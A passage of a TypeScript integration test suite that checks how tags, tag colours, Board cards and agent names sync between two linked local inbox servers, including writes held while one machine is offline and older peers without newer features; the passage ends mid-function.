      const bId = (JSON.parse(readFileSync(join(dataA, "inbox", "machines.json"), "utf8")) as Json).links[0].id as string;
      client = new Client({ name: "inbox-machines-tags", version: "1.0.0" });
      await client.connect(new StreamableHTTPClientTransport(new URL(`${at(b.port)}/mcp`)));
      const project = scratch("plannotator-tags-linked-project-");
      const send = async (body: string) => ((await client!.callTool({ name: "send_message", arguments: { project_path: project, agent_session: "ses_b", body } })) as { structuredContent: { thread_id: string } }).structuredContent.thread_id;
      const one = await send("First news");
      const two = await send("Second news");
      await waitFor("B's threads on A", async () => JSON.stringify((await list(a.port)).sections).includes(two));
      const view = async () => (((await (await fetch(`${at(a.port)}/api/inbox/machines`)).json()) as Json).machines as Json[]).find((m) => m.id === bId)!;
      expect((await view()).marks).toContain("tags");
      const aId = (await list(a.port)).self as string;
      const tagsOf = async (port: number, id: string) => ((await list(port)).sections as Json[]).flatMap((s) => s.threads as Json[]).find((row) => row.thread_id === id)?.tags ?? [];
      const live = (store: typeof a.store) => store.initiatives().filter((tag) => tag.deleted_at === null);

      // A's own Release, with A's own thread in it.
      const release = a.store.createInitiative({ name: "Release", by: { kind: "person" } });
      const ownProject = a.store.ensureProject({ name: "app", root: scratch("plannotator-tags-linked-own-") });
      const mine = a.store.sendMessage({ project_id: ownProject.id, author: { kind: "agent" as const, host: "claude-code", session: "ses_a", name: null }, body: "Own news" }).message.thread_id;
      expect((await post(a.port, `/api/inbox/threads/${mine}/tags`, { tag: release.id, on: true })).status).toBe(200);

      // Tagged from A by name: B holds no Release, so B makes it (the person's) and the thread is in it there only.
      expect((await forward(a.port, bId, `threads/${one}/tags`, { name: "Release", on: true })).status).toBe(200);
      const bRelease = live(b.store).find((tag) => tag.name === "Release")!;
      expect(bRelease.created_by).toEqual({ kind: "person" });
      expect(b.store.threadTags(one)).toEqual([bRelease.id]);
      expect(live(a.store).map((tag) => tag.id)).toEqual([release.id]);
      // The same name, cased and spaced otherwise, is the same tag there: nothing more is made.
      expect((await forward(a.port, bId, `threads/${two}/tags`, { name: " RELEASE ", on: true })).status).toBe(200);
      expect(live(b.store).map((tag) => tag.id)).toEqual([bRelease.id]);

      // A's merged list: one Release, its id on each machine; both machines' threads are in it.
      expect(((await list(a.port)).tags as Json[]).map((tag) => [tag.id, tag.name, tag.machines])).toEqual([[release.id, "Release", { [aId]: release.id, [bId]: bRelease.id }]]);
      for (const id of [mine, one, two]) expect(await tagsOf(a.port, id)).toEqual([release.id]);
      // B's own window: the same tag, B's id standing for it, holding the same threads.
      await waitFor("A's thread in B's Release", async () => JSON.stringify(await tagsOf(b.port, mine)) === JSON.stringify([bRelease.id]));
      expect(await tagsOf(b.port, one)).toEqual([bRelease.id]);
      expect(((await list(b.port)).tags as Json[]).map((tag) => tag.id)).toEqual([bRelease.id]);

      // Out from A, by name, on B.
      expect((await forward(a.port, bId, `threads/${two}/tags`, { name: "Release", on: false })).status).toBe(200);
      expect(b.store.threadTags(two)).toEqual([]);
      expect(await tagsOf(a.port, two)).toEqual([]);
      // Out in B's own window: A's list follows (`event: tags` on B's stream), with no write of A's.
      expect((await post(b.port, `/api/inbox/threads/${one}/tags`, { tag: bRelease.id, on: false })).status).toBe(200);
      await waitFor("the tag gone on A", async () => (await tagsOf(a.port, one)).length === 0);

      // Renamed from A's sidebar: this Inbox's tag, then B's by its id there.
      expect((await post(a.port, `/api/inbox/initiatives/${release.id}`, { op: "rename", name: "Ship" })).status).toBe(200);
      expect((await forward(a.port, bId, `initiatives/${bRelease.id}`, { op: "rename", name: "Ship" })).status).toBe(200);
      expect(b.store.initiative(bRelease.id)!.name).toBe("Ship");
      expect(((await list(a.port)).tags as Json[]).map((tag) => [tag.name, tag.machines])).toEqual([["Ship", { [aId]: release.id, [bId]: bRelease.id }]]);

      // B away: a tag waits (202, nothing made here) and lands, made there by name.
      await client.close();
      client = null;
      b.stop();
      await waitFor("B offline on A", async () => (await view()).state === "offline", 30_000);
      const held = await forward(a.port, bId, `threads/${two}/tags`, { name: "Billing", on: true });
      expect(held.status).toBe(202);
      expect(live(a.store).some((tag) => tag.name === "Billing")).toBe(false);
      b = await start(dataB);
      await waitFor("the held tag on B", () => live(b.store).some((tag) => tag.name === "Billing" && b.store.threadTags(two).includes(tag.id)), 45_000);
      await waitFor("Billing on A, B's id standing for it", async () => ((await list(a.port)).tags as Json[]).some((tag) => tag.name === "Billing" && JSON.stringify(tag.machines) === JSON.stringify({ [bId]: tag.id })), 15_000);
      expect(live(a.store).some((tag) => tag.name === "Billing")).toBe(false);
    } finally {
      await client?.close().catch(() => {});
      a.stop();
      b.stop();
    }
  }, 120_000);

  test("a tag made in A's Board Tags dialog, with no thread in it, is listed on B by name; renamed, deleted and brought back from B, on A", async () => {
    const dataA = scratch("plannotator-tags-board-a-");
    const dataB = scratch("plannotator-tags-board-b-");
    const a = await start(dataA);
    const b = await start(dataB);
    try {
      const offered = (await (await fetch(`${at(b.port)}/api/inbox/machines/offer`, { method: "POST", headers: { "Content-Type": "application/json" }, body: "{}" })).json()) as Json;
      const linked = await fetch(`${at(a.port)}/api/inbox/machines/link`, { method: "POST", headers: { "Content-Type": "application/json" }, body: JSON.stringify({ link: offered.link, address: at(b.port), back: at(a.port) }) });
      expect(linked.status).toBe(201);
      const aId = (await list(a.port)).self as string;
      const tagsOn = async (port: number) => ((await list(port)).tags as Json[]).map((tag) => [tag.name, tag.machines]);
      const made = await post(a.port, "/api/inbox/initiatives", { name: "Roadmap" });
      expect(made.status).toBe(200);
      const roadmap = ((await made.json()) as Json).initiative as Json;
      await waitFor("A's Roadmap on B", async () => JSON.stringify(await tagsOn(b.port)) === JSON.stringify([["Roadmap", { [aId]: roadmap.id }]]), 30_000);
      expect(b.store.initiatives()).toEqual([]);

      expect((await forward(b.port, aId, `initiatives/${roadmap.id}`, { op: "rename", name: "Plan" })).status).toBe(200);
      expect(a.store.initiative(roadmap.id as string)!.name).toBe("Plan");
      await waitFor("the rename on B", async () => JSON.stringify(await tagsOn(b.port)) === JSON.stringify([["Plan", { [aId]: roadmap.id }]]), 30_000);

      expect((await forward(b.port, aId, `initiatives/${roadmap.id}`, { op: "delete" })).status).toBe(200);
      expect(a.store.initiative(roadmap.id as string)!.deleted_at).not.toBeNull();
      await waitFor("gone on B", async () => (await tagsOn(b.port)).length === 0, 30_000);
      expect((await forward(b.port, aId, `initiatives/${roadmap.id}`, { op: "restore" })).status).toBe(200);
      await waitFor("back on B", async () => JSON.stringify(await tagsOn(b.port)) === JSON.stringify([["Plan", { [aId]: roadmap.id }]]), 30_000);
    } finally {
      a.stop();
      b.stop();
    }
  }, 120_000);

  test("tag colours across two linked machines: one colour per tag and one switch on both, the same rule on each, a change on either reaching the other live", async () => {
    const dataA = scratch("plannotator-tag-colours-a-");
    const dataB = scratch("plannotator-tag-colours-b-");
    const a = await start(dataA);
    const b = await start(dataB);
    try {
      const offered = (await (await fetch(`${at(b.port)}/api/inbox/machines/offer`, { method: "POST", headers: { "Content-Type": "application/json" }, body: "{}" })).json()) as Json;
      const linked = await fetch(`${at(a.port)}/api/inbox/machines/link`, { method: "POST", headers: { "Content-Type": "application/json" }, body: JSON.stringify({ link: offered.link, address: at(b.port), back: at(a.port) }) });
      expect(linked.status).toBe(201);
      const bId = (JSON.parse(readFileSync(join(dataA, "inbox", "machines.json"), "utf8")) as Json).links[0].id as string;
      const colourOf = async (port: number, name: string) => ((await list(port)).tags as Json[]).find((tag) => (tag.name as string).toLowerCase() === name)?.look?.colour;
      const shownOn = async (port: number) => ((await list(port)).tag_colours as Json).show;
      // A's Release first, so its colour is the one both keep; B's own first tag takes Green, so its Release is Indigo.
      const GREEN = "#14cc61";
      const release = a.store.createInitiative({ name: "Release", by: { kind: "person" } });
      b.store.createInitiative({ name: "Windows", by: { kind: "person" } });
      const bRelease = b.store.createInitiative({ name: "release", by: { kind: "person" } });
      expect(a.store.tagLook(release.id)?.colour).toBe(GREEN);
      expect(b.store.tagLook(bRelease.id)?.colour).toBe("#b1b7fd");
      await waitFor("B's tags on A", async () => (await colourOf(a.port, "windows")) === GREEN, 30_000);
      expect(await colourOf(a.port, "release")).toBe(GREEN);
      await waitFor("A's Release on B", async () => (await colourOf(b.port, "release")) === GREEN, 30_000);
      expect(((((await (await fetch(`${at(a.port)}/api/inbox/machines`)).json()) as Json).machines as Json[]).find((m) => m.id === bId)!.marks as string[])).toContain("tag-colours");

      // Picked on A: A's copy, then B's by its id there (the window's write); both read the pick.
      const picked = "2026-11-13T10:00:00.000Z";
      expect((await post(a.port, "/api/inbox/tag-colours", { tag: release.id, colour: "#ff6a00", at: picked })).status).toBe(200);
      expect((await forward(a.port, bId, "tag-colours", { tag: bRelease.id, colour: "#ff6a00", at: picked })).status).toBe(200);
      expect(b.store.tagLook(bRelease.id)).toEqual({ colour: "#ff6a00", by: "person", at: picked });
      await waitFor("the pick on B", async () => (await colourOf(b.port, "release")) === "#ff6a00", 30_000);
      expect(await colourOf(a.port, "release")).toBe("#ff6a00");

      // Picked later in B's own window only: the later pick wins on both.
      expect((await post(b.port, "/api/inbox/tag-colours", { tag: bRelease.id, colour: "red", at: "2026-11-13T11:00:00.000Z" })).status).toBe(200);
      await waitFor("B's later pick on A", async () => (await colourOf(a.port, "release")) === "red", 30_000);
      expect(a.store.tagLook(release.id)?.colour).toBe("#ff6a00");
      // A held write from before lands on B late (the outbox after a sleep): B keeps the later pick, so both stay red.
      expect((await forward(a.port, bId, "tag-colours", { tag: bRelease.id, colour: "amber", at: "2026-11-13T10:30:00.000Z" })).status).toBe(200);
      expect(b.store.tagLook(bRelease.id)?.colour).toBe("red");
      expect(await colourOf(a.port, "release")).toBe("red");

      // Show tag colors: on until set; off from A (here and on B); on again in B's window, later, wins on A too.
      expect(await shownOn(a.port)).toBe(true);
      expect((await post(a.port, "/api/inbox/tag-colours", { show: false, at: "2026-11-13T12:00:00.000Z" })).status).toBe(200);
      expect((await forward(a.port, bId, "tag-colours", { show: false, at: "2026-11-13T12:00:00.000Z" })).status).toBe(200);
      expect(await shownOn(b.port)).toBe(false);
      expect(await shownOn(a.port)).toBe(false);
      expect((await post(b.port, "/api/inbox/tag-colours", { show: true, at: "2026-11-13T13:00:00.000Z" })).status).toBe(200);
      await waitFor("B's switch on A", async () => (await shownOn(a.port)) === true, 30_000);

      // A pick from a machine whose clock runs far ahead is held to B's now plus a few minutes: B's next real pick wins on both.
      expect((await forward(a.port, bId, "tag-colours", { tag: bRelease.id, colour: "green", at: "2099-01-01T00:00:00.000Z" })).status).toBe(200);
      expect(Date.parse(b.store.tagLook(bRelease.id)!.at)).toBeLessThan(Date.now() + 10 * 60_000);
      await waitFor("the fast clock's pick on A", async () => (await colourOf(a.port, "release")) === "green", 30_000);
      expect((await post(b.port, "/api/inbox/tag-colours", { tag: bRelease.id, colour: "red", at: new Date().toISOString() })).status).toBe(200);
      expect(b.store.tagLook(bRelease.id)?.colour).toBe("red");
      await waitFor("B's real pick on A", async () => (await colourOf(a.port, "release")) === "red", 30_000);
    } finally {
      a.stop();
      b.stop();
    }
  }, 120_000);

  test("an older machine (its list names no `tags` mark): its rows are in no tag here and its tags are not listed; one that names it joins by name", async () => {
    const thread = "msg_01K0000000000000000000000T";
    const farTag = { id: "ini_01K0000000000000000000000F", name: "release", created_at: "2026-11-12T09:00:00.000Z", created_by: { kind: "person" }, updated_at: "2026-11-12T09:00:00.000Z", deleted_at: null };
    for (const marks of [["star", "priority"], ["star", "priority", "tags"]]) {
      const id = "ibx_01K0000000000000000000000T";
      const door = Bun.serve({
        hostname: "127.0.0.1",
        port: 0,
        idleTimeout: 0,
        fetch(req) {
          const route = new URL(req.url).pathname.replace("/api/inbox/device/", "");
          if (route === "health") return Response.json({ ok: true, inbox_id: id, machine_links: 1, version: "0.28.62" });
          if (route === "events") return new Response(new ReadableStream({ start: (c) => c.enqueue(new TextEncoder().encode(`event: hello\ndata: {"cursor":0}\n\n`)) }), { headers: { "Content-Type": "text/event-stream" } });
          const row = { thread_id: thread, project: { id: "prj_x" }, resolved_at: null, section: "new", last_at: "2026-11-12T09:00:00.000Z", tags: [farTag.id] };
          if (route === "threads") return Response.json({ cursor: 0, sections: [{ id: "new", threads: [row] }], projects: [], pins: [], marks, tags: [farTag] });
          return Response.json({ code: "device_route_not_found", error: "Not a phone route." }, { status: 404 });
        },
      });
      const dataDir = scratch("plannotator-tags-linked-older-");
      mkdirSync(join(dataDir, "inbox"), { recursive: true });
      writeFileSync(join(dataDir, "inbox", "machines.json"), JSON.stringify({ v: 1, self: { id: "ibx_01K00000000000000000000009" }, links: [{ id, name: "Mini", token: "tok_0", transport: { kind: "tailnet", url: at(door.port as number) }, device_id: null, linked_at: "2026-10-30T00:00:00Z" }] }), { mode: 0o600 });
      const inbox = await start(dataDir);
      try {
        const own = inbox.store.createInitiative({ name: "Release", by: { kind: "person" } });
        const view = async () => (((await (await fetch(`${at(inbox.port)}/api/inbox/machines`)).json()) as Json).machines as Json[]).find((m) => m.id === id);
        await waitFor("that machine's list", async () => typeof (await view())?.list_cursor === "number");
        const model = await list(inbox.port);
        const row = (model.sections as Json[]).flatMap((s) => s.threads as Json[]).find((r) => r.thread_id === thread)!;
        const self = model.self as string;
        if (marks.includes("tags")) {
          expect(row.tags).toEqual([own.id]);
          expect((model.tags as Json[]).map((tag) => [tag.id, tag.machines])).toEqual([[own.id, { [self]: own.id, [id]: farTag.id }]]);
        } else {
          expect(row.tags).toBeUndefined();
          expect((model.tags as Json[]).map((tag) => [tag.id, tag.machines])).toEqual([[own.id, { [self]: own.id }]]);
        }
      } finally {
        inbox.stop();
        door.stop(true);
      }
    }
  });

  const startBoard = (dataDir: string) => startInboxServer({ dataDir, binaryPath: null, phones: false, tailscale: scriptedTailscale().run, board: true });
  /** A window's merged Board: every card, each a linked machine's with its `machine`. */
  const board = async (port: number) => (await (await fetch(`${at(port)}/api/inbox/cards?machines=1`)).json()) as Json;
  const cardOn = async (port: number, id: string) => ((await board(port)).cards as Json[]).find((card) => card.id === id) ?? null;

  test("one Board on both: an agent's card on B is on A's, A's on B's; moved, tagged and edited from A on B; B's own move reaches A live; B away, it waits and lands", async () => {
    const dataA = scratch("plannotator-board-linked-a-");
    const dataB = scratch("plannotator-board-linked-b-");
    const a = await startBoard(dataA);
    let b = await startBoard(dataB);
    let client: Client | null = null;
    const stream = new AbortController();
    try {
      const offered = (await (await fetch(`${at(b.port)}/api/inbox/machines/offer`, { method: "POST", headers: { "Content-Type": "application/json" }, body: "{}" })).json()) as Json;
      const linked = await fetch(`${at(a.port)}/api/inbox/machines/link`, { method: "POST", headers: { "Content-Type": "application/json" }, body: JSON.stringify({ link: offered.link, address: at(b.port), back: at(a.port) }) });
      expect(linked.status).toBe(201);
      const bId = (JSON.parse(readFileSync(join(dataA, "inbox", "machines.json"), "utf8")) as Json).links[0].id as string;
      const view = async () => (((await (await fetch(`${at(a.port)}/api/inbox/machines`)).json()) as Json).machines as Json[]).find((m) => m.id === bId)!;
      await waitFor("B's list on A", async () => typeof (await view()).list_cursor === "number");
      expect((await view()).marks).toContain("cards");
      const aId = (await list(a.port)).self as string;

      // A card an agent on B makes, through B's own card tool (its words unchanged): B's store holds it.
      client = new Client({ name: "inbox-machines-board", version: "1.0.0" });
      await client.connect(new StreamableHTTPClientTransport(new URL(`${at(b.port)}/mcp`)));
      const project = scratch("plannotator-board-linked-project-");
      // Its project, the way it always gets one: a message.
      await client.callTool({ name: "send_message", arguments: { project_path: project, agent_session: "ses_b", body: "Starting the refund webhook" } });
      const made = (await client.callTool({ name: "card", arguments: { op: "create", title: "Refund webhook", column: "in_progress", project_path: project, agent_session: "ses_b", agent_host: "claude-code" } })) as { structuredContent: { card: { id: string } } };
      const far = made.structuredContent.card.id;
      // A's own card, from A's window.
      const ownProject = a.store.ensureProject({ name: "app", root: scratch("plannotator-board-linked-own-") });
      const mine = ((await (await post(a.port, "/api/inbox/cards", { project: ownProject.id, title: "Release notes", column: "todo", idempotency_key: "own-1" })).json()) as Json).card.id as string;
      expect(a.store.card(far)).toBeNull();
      expect(b.store.card(mine)).toBeNull();

      // Both on A's Board, B's named as B's, each once; and both on B's, A's named as A's.
      await waitFor("B's card on A's Board", async () => (await cardOn(a.port, far))?.machine === bId, 15_000);
      const onA = (await board(a.port)).cards as Json[];
      expect(onA.map((card) => card.id).sort()).toEqual([far, mine].sort());
      expect(onA.find((card) => card.id === mine)!.machine).toBeUndefined();
      expect(onA.find((card) => card.id === far)!.column).toBe("in_progress");
      await waitFor("A's card on B's Board", async () => (await cardOn(b.port, mine))?.machine === aId, 15_000);
      expect(((await board(b.port)).cards as Json[]).map((card) => card.id).sort()).toEqual([far, mine].sort());

      // A's window opens B's card through the forward: B's history.
      const opened = (await (await fetch(`${at(a.port)}/api/inbox/m/${bId}/cards/${far}`)).json()) as Json;
      expect(opened.card.id).toBe(far);
      expect((opened.history as Json[]).length).toBeGreaterThan(0);

      // Moved, edited and tagged from A: each lands on B, and A's Board reads it back.
      expect((await forward(a.port, bId, `cards/${far}`, { op: "move", column: "in_review" })).status).toBe(200);
      expect(b.store.card(far)!.column).toBe("in_review");
      expect((await cardOn(a.port, far))!.column).toBe("in_review");
      expect((await forward(a.port, bId, `cards/${far}`, { op: "edit", notes: "Retry the 409." })).status).toBe(200);
      expect(b.store.card(far)!.notes).toBe("Retry the 409.");
      const release = a.store.createInitiative({ name: "Release", by: { kind: "person" } });
      expect((await forward(a.port, bId, `cards/${far}`, { op: "initiative", name: "Release" })).status).toBe(200);
      const bRelease = b.store.initiatives().find((tag) => tag.name === "Release" && tag.deleted_at === null)!;
      expect(b.store.card(far)!.initiative).toBe(bRelease.id);
      expect(a.store.initiatives().map((tag) => tag.id)).toEqual([release.id]);
      // On A's Board the card is in A's Release: the one tag of that name, so the tag filter holds both machines' cards.
      expect((await cardOn(a.port, far))!.initiative).toBe(release.id);

      // B's own window moves it: A's window hears `event: cards`, and its Board follows with no write of A's.
      const frames = await fetch(`${at(a.port)}/api/inbox/events?machines=1`, { signal: stream.signal });
      const reader = frames.body!.getReader();
      expect((await post(b.port, `/api/inbox/cards/${far}`, { op: "move", column: "done" })).status).toBe(200);
      let heard = "";
      const deadline = Date.now() + 15_000;
      while (!heard.includes("event: cards") && Date.now() < deadline) {
        const { value, done } = await reader.read();
        if (done) break;
        heard += new TextDecoder().decode(value);
      }
      expect(heard).toContain("event: cards");
      expect((await cardOn(a.port, far))!.column).toBe("done");
      stream.abort();

      // B away: a move waits (202, nothing on A) and lands on B when it is back.
      await client.close();
      client = null;
      b.stop();
      await waitFor("B offline on A", async () => (await view()).state === "offline", 30_000);
      const held = await forward(a.port, bId, `cards/${far}`, { op: "move", column: "todo" });
      expect(held.status).toBe(202);
      expect(a.store.card(far)).toBeNull();
      b = await startBoard(dataB);
      await waitFor("the held move on B", () => b.store.card(far)?.column === "todo", 45_000);
      await waitFor("the move on A's Board", async () => (await cardOn(a.port, far))?.column === "todo", 15_000);
    } finally {
      stream.abort();
      await client?.close().catch(() => {});
      a.stop();
      b.stop();
    }
  }, 150_000);

  test("an older machine (its list names no `cards` mark): its Board is never asked and none of its cards are listed; one that names it is", async () => {
    const card = { id: "crd_01K0000000000000000000000C", project_id: "prj_01K0000000000000000000000C", title: "Far work", column: "todo", moved_at: "2026-11-12T09:00:00.000Z", heard_seq: 1, threads: [], prs: [], refs: [] };
    for (const marks of [["star", "priority", "tags"], ["star", "priority", "tags", "cards"]]) {
      const id = "ibx_01K0000000000000000000000C";
      let asked = 0;
      const door = Bun.serve({
        hostname: "127.0.0.1",
        port: 0,
        idleTimeout: 0,
        fetch(req) {
          const route = new URL(req.url).pathname.replace("/api/inbox/device/", "");
          if (route === "health") return Response.json({ ok: true, inbox_id: id, machine_links: 1, version: "0.28.62" });
          if (route === "events") return new Response(new ReadableStream({ start: (c) => c.enqueue(new TextEncoder().encode(`event: hello\ndata: {"cursor":0}\n\n`)) }), { headers: { "Content-Type": "text/event-stream" } });
          if (route === "threads") return Response.json({ cursor: 0, sections: [], projects: [], pins: [], marks, tags: [] });
          if (route === "cards") {
            asked += 1;
            return Response.json({ cursor: 0, cards: [card], threads: {}, initiatives: [], seen_seq: 0 });
          }
          return Response.json({ code: "device_route_not_found", error: "Not a phone route." }, { status: 404 });
        },
      });
      const dataDir = scratch("plannotator-board-linked-older-");
      mkdirSync(join(dataDir, "inbox"), { recursive: true });
      writeFileSync(join(dataDir, "inbox", "machines.json"), JSON.stringify({ v: 1, self: { id: "ibx_01K00000000000000000000009" }, links: [{ id, name: "Mini", token: "tok_0", transport: { kind: "tailnet", url: at(door.port as number) }, device_id: null, linked_at: "2026-10-30T00:00:00Z" }] }), { mode: 0o600 });
      const inbox = await startBoard(dataDir);
      try {
        const view = async () => (((await (await fetch(`${at(inbox.port)}/api/inbox/machines`)).json()) as Json).machines as Json[]).find((m) => m.id === id);
        await waitFor("that machine's list", async () => typeof (await view())?.list_cursor === "number");
        const cards = ((await board(inbox.port)).cards as Json[]).map((c) => [c.id, c.machine]);
        if (marks.includes("cards")) {
          expect(cards).toEqual([[card.id, id]]);
          expect(asked).toBe(1);
        } else {
          expect(cards).toEqual([]);
          expect(asked).toBe(0);
        }
      } finally {
        inbox.stop();
        door.stop(true);
      }
    }
  });
});

describe("an agent's face and given name on a linked machine live on that machine (approval inbox-linked-marks)", () => {
  const dirs: string[] = [];
  const sandboxWas = process.env.PLANNOTATOR_TEST_SANDBOX;
  beforeAll(() => {
    process.env.PLANNOTATOR_TEST_SANDBOX = "1";
  });
  afterAll(() => {
    if (sandboxWas === undefined) delete process.env.PLANNOTATOR_TEST_SANDBOX;
    else process.env.PLANNOTATOR_TEST_SANDBOX = sandboxWas;
    for (const dir of dirs) rmSync(dir, { recursive: true, force: true });
  });
  const scratch = (prefix: string) => {
    const dir = realpathSync(mkdtempSync(join(tmpdir(), prefix)));
    dirs.push(dir);
    return dir;
  };
  const start = (dataDir: string) => startInboxServer({ dataDir, binaryPath: null, phones: false, tailscale: scriptedTailscale().run });
  const at = (port: number) => `http://127.0.0.1:${port}`;
  const list = async (port: number) => (await (await fetch(`${at(port)}/api/inbox/threads?archived=exclude&snoozed=exclude&machines=1`)).json()) as Json;
  /** The faces a merged list carries for one machine's agents. */
  const facesOn = async (port: number, machine: string) => ((((await list(port)).agents as Json[]).find((group) => group.machine === machine)?.faces ?? null) as Json | null);
  const ownFaces = async (port: number) => ((await (await fetch(`${at(port)}/api/inbox/agent-faces`)).json()) as Json).faces as Json;
  const post = async (port: number, path: string, body: Json) => {
    const health = (await (await fetch(`${at(port)}/api/inbox/health`)).json()) as Json;
    return fetch(`${at(port)}${path}`, { method: "POST", headers: { "Content-Type": "application/json" }, body: JSON.stringify({ serverSession: health.serverSession, ...body }) });
  };
  let keys = 0;
  /** A's window writing to B through the forward, with the key the window adds. */
  const forward = (port: number, machine: string, body: Json) => post(port, `/api/inbox/m/${machine}/agent-faces`, { idempotency_key: `window-face-${++keys}`, ...body });
  /** A's window stream, read until `want` is heard (or the time is up): the frames heard. */
  const heard = async (port: number, want: (event: string) => boolean, act: () => Promise<unknown>) => {
    const abort = new AbortController();
    const timer = setTimeout(() => abort.abort(), 15_000);
    const events: string[] = [];
    try {
      const response = await fetch(`${at(port)}/api/inbox/events?machines=1`, { signal: abort.signal });
      const decoder = new TextDecoder();
      let buffer = "";
      let acted = false;
      for await (const chunk of response.body as unknown as AsyncIterable<Uint8Array>) {
        buffer += decoder.decode(chunk, { stream: true });
        let cut: number;
        while ((cut = buffer.indexOf("\n\n")) >= 0) {
          const event = /^event: (.+)$/m.exec(buffer.slice(0, cut))?.[1] ?? "message";
          buffer = buffer.slice(cut + 2);
          events.push(event);
          if (!acted && event === "machines") {
            acted = true;
            await act();
          }
          if (acted && want(event)) return events;
        }
      }
    } catch {
      // Timed out: the caller's expectation fails.
    } finally {
      clearTimeout(timer);
      abort.abort();
    }
    return events;
  };

  test("set from A on B's agent: stored only on B, shown by both, B's own change reaches A without a read of A's; B away, it waits and lands", async () => {
    const dataA = scratch("plannotator-face-linked-a-");
    const dataB = scratch("plannotator-face-linked-b-");
    const a = await start(dataA);
    let b = await start(dataB);
    try {
      const offered = (await (await fetch(`${at(b.port)}/api/inbox/machines/offer`, { method: "POST", headers: { "Content-Type": "application/json" }, body: "{}" })).json()) as Json;
      const linked = await fetch(`${at(a.port)}/api/inbox/machines/link`, { method: "POST", headers: { "Content-Type": "application/json" }, body: JSON.stringify({ link: offered.link, address: at(b.port), back: at(a.port) }) });
      expect(linked.status).toBe(201);
      const bId = (JSON.parse(readFileSync(join(dataA, "inbox", "machines.json"), "utf8")) as Json).links[0].id as string;
      const view = async () => (((await (await fetch(`${at(a.port)}/api/inbox/machines`)).json()) as Json).machines as Json[]).find((m) => m.id === bId)!;
      await waitFor("B's list on A", async () => typeof (await view()).list_cursor === "number");
      expect((await view()).marks).toEqual(expect.arrayContaining(["agent-face", "agent-name"]));
      // Nothing set yet: B's group carries its (empty) faces, so A knows B keeps them.
      expect(await facesOn(a.port, bId)).toEqual({});

      // A face from A: one copy, in B's file. A's answer comes after its list of B was read, so its next read shows it.
      const set = await forward(a.port, bId, { agent: "ses_b", sessions: ["ses_b_before"], face: "glass-red" });
      expect(set.status).toBe(200);
      expect((((await set.json()) as Json).faces as Json).ses_b.face).toBe("glass-red");
      expect((await ownFaces(b.port)).ses_b).toEqual({ face: "glass-red", sessions: ["ses_b_before"] });
      expect((await ownFaces(a.port)).ses_b).toBeUndefined();
      expect(existsSync(join(dataA, "inbox", "agent-faces.json"))).toBe(false);
      expect(((await facesOn(a.port, bId)) as Json).ses_b.face).toBe("glass-red");
      // This Inbox's own group never carries faces to its own window (it reads them apart).
      expect(((await list(a.port)).agents as Json[])[0]!.faces).toBeUndefined();

      // A given name from A, in the same entry on B.
      expect((await forward(a.port, bId, { agent: "ses_b", name: "Retry worker" })).status).toBe(200);
      expect((await ownFaces(b.port)).ses_b).toEqual({ face: "glass-red", sessions: ["ses_b_before"], name: "Retry worker" });
      expect(((await facesOn(a.port, bId)) as Json).ses_b.name).toBe("Retry worker");

      // Changed in B's own window: A's windows hear `agent-faces` and A's list follows, with no write of A's.
      const frames = await heard(a.port, (event) => event === "agent-faces", () => post(b.port, "/api/inbox/agent-faces", { agent: "ses_b", face: "yellow" }));
      expect(frames).toContain("agent-faces");
      expect(((await facesOn(a.port, bId)) as Json).ses_b.face).toBe("yellow");

      // B away: the face waits in A's outbox (202, nothing stored on A) and lands when B is back.
      b.stop();
      await waitFor("B offline on A", async () => (await view()).state === "offline", 30_000);
      const held = await forward(a.port, bId, { agent: "ses_b", face: "glass-teal" });
      expect(held.status).toBe(202);
      expect(existsSync(join(dataA, "inbox", "agent-faces.json"))).toBe(false);
      b = await start(dataB);
      await waitFor("the held face on B", async () => (await ownFaces(b.port)).ses_b?.face === "glass-teal", 45_000);
      await waitFor("the face on A", async () => ((await facesOn(a.port, bId)) as Json | null)?.ses_b?.face === "glass-teal", 15_000);
      expect((await ownFaces(a.port)).ses_b).toBeUndefined();
    } finally {
      a.stop();
      b.stop();
    }
  }, 120_000);

  test("an older machine (its list names no agent marks, its agents group no faces): its group here carries none", async () => {
    const id = "ibx_01K0000000000000000000000F";
    for (const marks of [["star"], ["star", "agent-face", "agent-name"]]) {
      const faces: Json = marks.length > 1 ? { faces: { ses_m: { face: "glass-blue", sessions: [], name: "Docs pass" } }, faces_rev: 3 } : {};
      const door = Bun.serve({
        hostname: "127.0.0.1",
        port: 0,
        idleTimeout: 0,
        fetch(req) {
          const route = new URL(req.url).pathname.replace("/api/inbox/device/", "");
          if (route === "health") return Response.json({ ok: true, inbox_id: id, machine_links: 1, version: "0.29.0" });
          if (route === "events") return new Response(new ReadableStream({ start: (c) => c.enqueue(new TextEncoder().encode(`event: hello\ndata: {"cursor":0}\n\n`)) }), { headers: { "Content-Type": "text/event-stream" } });
          const agent = { id: "ses_m", session: "ses_m", host: "pi", state: "idle", project: null };
          if (route === "threads") return Response.json({ cursor: 0, sections: [], projects: [], marks, agents: [{ agents: [agent], total: 1, ended_today: 0, ...faces }] });
          return Response.json({ code: "device_route_not_found", error: "Not a phone route." }, { status: 404 });
        },
      });
      const dataDir = scratch("plannotator-face-linked-older-");
      mkdirSync(join(dataDir, "inbox"), { recursive: true });
      writeFileSync(join(dataDir, "inbox", "machines.json"), JSON.stringify({ v: 1, self: { id: "ibx_01K00000000000000000000008" }, links: [{ id, name: "Mini", token: "tok_0", transport: { kind: "tailnet", url: at(door.port as number) }, device_id: null, linked_at: "2026-10-30T00:00:00Z" }] }), { mode: 0o600 });
      const inbox = await start(dataDir);
      try {
        const view = async () => (((await (await fetch(`${at(inbox.port)}/api/inbox/machines`)).json()) as Json).machines as Json[]).find((m) => m.id === id);
        await waitFor("that machine's list", async () => typeof (await view())?.list_cursor === "number");
        expect((await view())!.marks).toEqual(marks);
        expect(await facesOn(inbox.port, id)).toEqual(marks.length > 1 ? faces.faces : null);
      } finally {
        inbox.stop();
        door.stop(true);
      }
    }
  });
});

describe("linked machines through the forward, over the tailnet", () => {
  const MAGIC = "laptop.tail0000.ts.net";
  const OWNER = "owner@example.com";
  /** The login a tagged machine (no Tailscale owner) names as its owner in `inboxTailscaleAllow`. */
  const ALLOWED = "allowed@example.com";
  const roots: string[] = [];
  const restore: (() => void)[] = [];
  afterAll(() => {
    for (const undo of restore.splice(0)) undo();
    for (const root of roots) rmSync(root, { recursive: true, force: true });
  });
  const tomorrow = () => new Date(Date.now() + 24 * 60 * 60_000).toISOString();

  /** Tailscale as a script: who owns this machine (`status --json`; a tagged device has no owner), and serve on, off and status. */
  function ownedTailscale(tagged = false) {
    const serve = new Map<number, string>();
    const run: TailscaleRunner = (args) => {
